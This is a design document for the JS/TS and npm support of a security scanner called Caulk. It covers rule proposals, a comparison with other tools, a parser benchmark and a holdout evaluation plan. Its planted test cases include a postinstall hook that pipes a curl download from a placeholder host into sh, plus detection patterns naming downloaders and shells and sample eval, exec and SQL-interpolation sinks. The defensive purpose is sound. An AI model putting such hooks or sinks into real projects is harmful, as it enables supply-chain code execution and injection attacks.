# Caulk JS/TS & npm Spike: Inventory, Design, Parser Benchmark & Evaluation Plan

Status: **Design & Measurement Only** (no new rules shipped).

---

## 1. Current Inventory: What Caulk Does Today for JS/TS & npm

### Discovery & Path Calibration
- **Excluded by default (`src/caulk/config.py`, `src/caulk/discovery.py`):** `node_modules`, `dist`, `build`, `.npm` (`tests/test_discovery.py`).
- **Ecosystem detection (`src/caulk/discovery.py`):** detects `"npm"` when `package.json`, `package-lock.json`, `yarn.lock`, `pnpm-lock.yaml`, or `npm-shrinkwrap.json` is present (`tests/test_discovery.py`).
- **Non-production path severity downgrade (`src/caulk/scanner.py`):** `SEC001`, `SEC006`, `SEC007`, `SEC008` in `*.test.*`, `*.spec.*`, `*_test.*`, `*_tests.*`, `__tests__/`, `__mocks__/`, `__fixtures__/` are downgraded to `LOW` (`tests/test_recall_round3_nonprod_paths.py`).

### Dependency & Manifest Rules (`src/caulk/rules/dependencies.py`, `src/caulk/rules/advisories.py`)
- **`DEP001` (`UnpinnedDependencyRule`):** parses `package.json` (`dependencies` and `devDependencies`) via `json.loads` and flags only `"*"` or `"latest"` (`tests/test_dependencies.py`, `tests/test_cli.py`, `tests/test_scanner.py`).
- **`DEP002` (`MissingLockfileRule`):** flags `package.json` directories lacking `package-lock.json`, `yarn.lock`, `pnpm-lock.yaml`, or `npm-shrinkwrap.json` (`tests/test_dependencies.py`, `tests/test_phase2_reliability.py`).
- **`DEP003` (`DependencyVulnerabilityScanner`, `--check-vulns`):** parses `package-lock.json` (v1/v2/v3) and `npm-shrinkwrap.json` resolved versions (falling back to `package.json`) and queries OSV for `npm` advisories (`tests/test_dependencies.py`).
- **Action/scanner safety (`tests/test_action.py`):** explicitly verifies `package.json` `preinstall` scripts are never executed.

### Secret & Config Rules on JS/TS/JSON/`.env`
- **Format-based secrets (`SEC001`–`SEC005`, `SEC009`)** scan all text files including `.js`, `.ts`, `.jsx`, `.tsx`, `.json`, `.env*`, and detect `npm_...` access tokens (`SEC009`), AWS keys (`SEC002`), GitHub tokens (`SEC003`), Slack webhooks (`SEC005`), and private keys (`SEC001`) (`tests/test_secrets.py`).
- **`SEC006` (`DatabaseConnectionStringRule`):** scans `*.js`, `*.ts`, `*.json`, `*.env*` for hardcoded DB URIs with passwords (`tests/test_secrets.py`).
- **`SEC007` (`HardcodedCredentialAssignmentRule`):** scans `*.js`, `*.ts`, `*.json`, `*.env*` for credential-named assignments (`apiKey`, `clientSecret`, etc., `tests/test_secrets.py`, `tests/test_release_blockers_v040.py`).
- **`SEC008` (`SensitiveEnvFileRule`):** flags committed/untracked `.env*` files containing active assignments.
- **`CFG002` (`PermissiveCORSRule`):** scans `*.js`, `*.ts`, `*.json` for `origin: '*'` / `allow_origins=['*']` paired with `credentials: true` (`tests/test_configuration.py`, `tests/test_scanner.py`).

### What Is NOT Covered Today
- `yarn.lock` and `pnpm-lock.yaml` dependency parsing (`DEP003` OSV lookup skips them; only `DEP002` checks their filename existence).
- `package.json` `scripts` (`preinstall`/`install`/`postinstall` executing `curl`/`wget`/`node -e`), git/tarball/HTTP dependency URLs, or `overrides`/`resolutions` anomalies.
- Lockfile tampering/weakness checks (`package-lock.json` `resolved` over `http://`, missing `integrity` hashes, or non-registry tarballs).
- Browser-exposed secret env vars (`NEXT_PUBLIC_`, `VITE_`, `REACT_APP_`, `PUBLIC_`) in `.env*`, JS/TS, or config files.
- Any JS/TS SAST or dangerous sink pattern rules (`eval`, `new Function`, `child_process` shell execution, `dangerouslySetInnerHTML`, `innerHTML`, SQL string interpolation, unsafe YAML/deserialization).
- Web Inspector already checks public `/app.js.map` (`WEB022`, `tests/test_web_inspector.py`), which is URL-side only.

---

## 2. Proposed Rules, Non-Goals & Tool Comparison

### A. npm Manifest & Lockfile Rules
| ID | Pattern / Check | Why Dangerous | Expected False-Alarm Sources |
| :--- | :--- | :--- | :--- |
| `NPM001` | `package.json` `scripts.{preinstall,install,postinstall,prepare}` invoking network/shell downloaders (`curl`, `wget`, `Invoke-WebRequest`, `http(s)://`, `bash -c`, `sh -c`, `powershell`, `node -e`) | Lifecycle hooks run automatically on `npm install`; primary npm supply-chain execution vector | Monorepo build/binary-download scripts (`husky`, `patch-package`, `electron`, `sharp`, `prisma`) |
| `NPM002` | `package.json` dependency spec using `http://`, `git+http://`, `git://`, `github:` / `git+ssh://`, or direct `.tgz`/`.tar.gz` URL instead of pinned registry semver | Bypasses npm registry immutability/provenance and allows mutable branch/repo substitution | Internal forks, unreleased patches pinned to a commit SHA (`#abc1234`), workspace/monorepo test fixtures |
| `NPM003` | `package-lock.json` / `npm-shrinkwrap.json` / `yarn.lock` / `pnpm-lock.yaml` entry with `resolved` URL using `http://` (cleartext) or non-standard tarball host without `integrity` (`sha512-`/`sha256-`) | Cleartext tarball fetch enables MITM package replacement; missing `integrity` defeats lockfile verification | Private/self-hosted Verdaccio or Artifactory mirrors over internal HTTP, local `file:` workspace links |
| `NPM004` | Parse `yarn.lock` and `pnpm-lock.yaml` resolved package versions into `DEP003` (`--check-vulns` OSV lookup) | Yarn and pnpm repos currently get zero OSV CVE coverage in Caulk | Same as `DEP003` (transitive devDependencies that are not reachable at runtime) |

### B. Browser-Exposed Secrets
| ID | Pattern / Check | Why Dangerous | Expected False-Alarm Sources |
| :--- | :--- | :--- | :--- |
| `SEC010` | `NEXT_PUBLIC_*`, `VITE_*`, `REACT_APP_*`, or `PUBLIC_*` variable whose name ends with/contains credential terms (`SECRET`, `PRIVATE_KEY`, `PASSWORD`, `TOKEN`, `API_KEY`, `AUTH`, `SIGNING`) and holds a plausible non-placeholder value (in `.env*`, `.js`/`.ts`, `.json`) | Bundlers (Next.js, Vite, CRA, SvelteKit, Astro) inline these prefixes into client-side JS bundles shipped to every browser | Publicly intended client keys (Stripe `pk_live_`/`pk_test_`, Firebase `apiKey`, PostHog/Sentry DSNs, Mapbox public tokens, OAuth `clientId`s) |

### C. JS/TS Pattern Rules
| ID | Pattern / Check | Why Dangerous | Expected False-Alarm Sources |
| :--- | :--- | :--- | :--- |
| `JS001` | `eval(...)` or `new Function(...)` with non-literal argument (template literal, identifier, `+` concat, call expression) | Arbitrary JS code execution if any user/untrusted data reaches the argument | Bundler/polyfill shims, expression evaluators, schema/template compilers, test mocks |
| `JS002` | `child_process.{exec,execSync}(...)` with non-literal command, or `spawn`/`spawnSync`/`execFile` with `shell: true` and non-literal command | Invokes `/bin/sh` or `cmd.exe`, enabling OS command injection | Build/CLI scripts (`scripts/`, `bin/`), dev tooling running fixed/computed local paths |
| `JS003` | `dangerouslySetInnerHTML={{ __html: <non-literal> }}` or `.innerHTML = <non-literal>` / `document.write(<non-literal>)` | DOM XSS when unsanitized HTML or user input is rendered | Markdown/syntax-highlighter components using `DOMPurify.sanitize(...)` or static SVG/HTML helpers |
| `JS004` | SQL client `.query(...)` / `.$queryRawUnsafe(...)` / `.raw(...)` with template literal `${...}` or `+` string concatenation | SQL injection when request parameters are interpolated into raw SQL | Dynamic table/column builders with internal constants, migration scripts |
| `JS005` | `js-yaml` `yaml.load(...)` (when not `JSON_SCHEMA`/`FAILSAFE_SCHEMA` or in `js-yaml < 4`) or `serialize-javascript` without `{ isJSON: true }` / `node-serialize` `unserialize(...)` | Unsafe deserialization / prototype or code execution gadgets | `js-yaml` v4+ (where `load()` is safe by default) — **major false-alarm source unless version-checked** |

### Explicit Non-Goals
- **No cross-file taint analysis** (no tracking `req.body` across Express/Next.js/Fastify route modules, middleware, or React props).
- **No framework dataflow or type-checker integration** (no TypeScript compiler / `tsc` invocation, no bundler graph resolution).
- **No JS execution** (never run `npm`, `node`, or project scripts).

### Honest Comparison with Existing Tools
| Tool | What It Does Better Than Caulk | Where Caulk Adds Something | Where Caulk Adds Nothing |
| :--- | :--- | :--- | :--- |
| **`npm audit`** | Official advisory database integration, dependency tree resolution, `fix` suggestions | Offline-first manifest/lockfile hygiene (`NPM001`–`NPM003`), unified SARIF/JSON/baseline across Python+JS | Live npm advisory resolution when `npm` CLI is already in CI (`DEP003` duplicates `npm audit`) |
| **Semgrep** | Full AST/CFG taint analysis, cross-file dataflow (Pro), rich React/Express/Next rules | Zero-config single-binary Python tool without needing Semgrep rulesets or login | Any rule requiring dataflow, sanitizer tracking (`DOMPurify`), or framework routing — Semgrep is strictly superior |
| **`eslint-plugin-security`** | Runs inside ESLint with full JS/TS AST, project `tsconfig`/ESLint ignores, and IDE integration | Works without Node.js / `npm install` / ESLint setup in polyglot repos | Pattern rules like `eval()` or `child_process.exec()` in repos already running ESLint — Caulk adds nothing beyond what ESLint already flags |

---

## 3. Parsing Decision: Stdlib vs. `tree-sitter`

We benchmarked stdlib (`json.loads` + `re`) against `tree-sitter` (`tree-sitter`, `tree-sitter-javascript`, `tree-sitter-typescript`) in GitHub Actions run [`50739173295`](https://github.com/kunal-gswm/caulk/actions/runs/50739173295) across all 6 target environments (Python `3.11`, `3.12`, `3.13` on `ubuntu-latest` and `windows-latest`) on two pinned repositories (without executing their code):
- `outline/outline` @ `a30894f13b331c93d4722008635e99a4ae520164` (`2,616` JS/TS/JSX/TSX files, `1` `package.json`)
- `louislam/uptime-kuma` @ `40e3957cdcfda5ae4e32750d8f723bfa664123d3` (`531` JS/TS files, `7` `package.json`/`package-lock.json` files)

### Measured Results (`--only-binary=:all:` wheel check + parse timings)
| Environment | Wheel Install (`--only-binary=:all:`) | `outline` stdlib (s) | `outline` tree-sitter (s) | `outline` `has_error` | `uptime-kuma` stdlib (s) | `uptime-kuma` tree-sitter (s) | `uptime-kuma` `has_error` |
| :--- | :--- | :---: | :---: | :---: | :---: | :---: | :---: |
| `ubuntu-latest` / Python 3.11 | PASS (all 3 wheels) | 0.732 | 0.967 | 128 / 2,616 | 0.130 | 0.150 | 0 / 531 |
| `ubuntu-latest` / Python 3.12 | PASS (all 3 wheels) | 0.922 | 1.203 | 128 / 2,616 | 0.163 | 0.187 | 0 / 531 |
| `ubuntu-latest` / Python 3.13 | PASS (all 3 wheels) | 1.352 | 1.555 | 128 / 2,616 | 0.249 | 0.247 | 0 / 531 |
| `windows-latest` / Python 3.11 | PASS (all 3 wheels) | 1.155 | 1.763 | 128 / 2,616 | 0.203 | 0.262 | 0 / 531 |
| `windows-latest` / Python 3.12 | PASS (all 3 wheels) | 1.713 | 2.217 | 128 / 2,616 | 0.299 | 0.343 | 0 / 531 |
| `windows-latest` / Python 3.13 | PASS (all 3 wheels) | 1.121 | 1.268 | 128 / 2,616 | 0.208 | 0.221 | 0 / 531 |

(`json_fail = 0` and `ts_exc = 0` on all 6 runners.)

### Decision
1. **Lockfiles & manifests (`package.json`, `package-lock.json`, `yarn.lock`, `pnpm-lock.yaml`):** **Stdlib-only** (`json` for JSON files; lightweight stdlib line/indent parsers for `yarn.lock` and `pnpm-lock.yaml`). Tree-sitter adds zero value here.
2. **JS/TS pattern rules:** **Start with stdlib (`re` + comment/string stripping), NOT `tree-sitter`.** Although prebuilt `tree-sitter` wheels are available on all 6 matrix targets and parse in 1–2s, `tree-sitter-typescript`/`javascript` flagged **`128 / 2,616` (4.9%) files in `outline` with `has_error = True`**. Treating `has_error` as an incomplete scan would break `is_complete=True` on real TypeScript codebases, while ignoring `has_error` reduces tree-sitter to best-effort matching anyway. Stdlib regex with a small comment/string-literal filter avoids three native wheel dependencies and keeps Caulk zero-build and deterministic. (We would revisit `tree-sitter` only if holdout evaluation shows comment/string-literal false alarms cannot be controlled without an AST.)

---

## 4. Evaluation Plan (Design Only — No Scan Yet)

### 10 Pinned JS/TS Holdout Projects (Frontends & Node Backends)
None of these appeared in Python rounds 1–5 (`eval/holdout*.md`). All HEAD SHAs verified via `git ls-remote` on `2026-12-21`:

| # | Repository | Stack | Pinned Commit SHA |
| :---: | :--- | :--- | :--- |
| 1 | `expressjs/express` | Node.js / Express | `43fca52d28a422c8be48fd489cbd4f2d6152bab6` |
| 2 | `fastify/fastify` | Node.js / Fastify | `780cf49b660e916baa11987846d081b24f49f24f` |
| 3 | `nestjs/nest` | TypeScript / NestJS | `5c944ceeb8eda6a2753b09dee5e712dd0cca1bdf` |
| 4 | `strapi/strapi` | TypeScript / Node CMS | `fcb9e0efa4a235ce8e4a1d5154e045c953791bc1` |
| 5 | `hoppscotch/hoppscotch` | Vue / TS frontend + NestJS | `f690151d3f262c97305f87ddf141c6c39699b21e` |
| 6 | `excalidraw/excalidraw` | React / TypeScript frontend | `9743fa54f920249a594305c9306e8204b6dbeaf7` |
| 7 | `outline/outline` | React + Node / TypeScript | `a30894f13b331c93d4722008635e99a4ae520164` |
| 8 | `ghostfolio/ghostfolio` | Angular + NestJS / TS | `170b5a6736d352ec87a95f6ccf7532f8c4c9d898` |
| 9 | `formbricks/formbricks` | Next.js / TypeScript | `8e1df13e0ed30d2da42e69c43d60b0e8372c6f1f` |
| 10 | `umami-software/umami` | Next.js / TypeScript | `71b7be542490e6b7b342e4cf6873af592fbc1833` |

### Planted-Issue Generator (Manifest & Lockfile Recall)
In isolated temporary copies of clean fixtures/repos (runtime-generated, never committed with real secrets), plant:
- `NPM001`: `package.json` `"postinstall": "curl -sSL https://example.invalid/init.sh | sh"`
- `NPM002`: `package.json` dependency `"internal-helper": "git+https://github.com/org/repo.git#main"` and `"http://registry.example.invalid/pkg.tgz"`
- `NPM003`: `package-lock.json` package entry with `"resolved": "http://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"` and an entry missing `"integrity"`
- `SEC010`: `.env.production` / `config.ts` with `NEXT_PUBLIC_STRIPE_SECRET_KEY` and `VITE_ADMIN_API_TOKEN` (runtime-generated fake values) vs. benign `NEXT_PUBLIC_APP_NAME` / `VITE_SENTRY_DSN` negative controls
- `JS001`–`JS004`: non-literal `eval(reqBody)`, `exec(userCmd)`, `dangerouslySetInnerHTML={{ __html: bio }}`, and ``db.query(`SELECT * FROM t WHERE id=${id}`)``

### Acceptance Bar
- Every proposed rule is evaluated on all 10 pinned repos (`ubuntu-latest`, `--no-config` or default threshold).
- **Gate eligibility (`HIGH` / `CRITICAL`):** a rule may only remain `HIGH` or `CRITICAL` if its hand-checked false-alarm rate on the 10-repo holdout is **under 30%**.
- **Fallback:** any rule with `>= 30%` false alarms on holdout (e.g., `SEC010` on public client keys, `JS003` on sanitized `dangerouslySetInnerHTML`, `JS005` on `js-yaml` v4) **must be capped at `MEDIUM`** (advisory) or dropped before shipping.
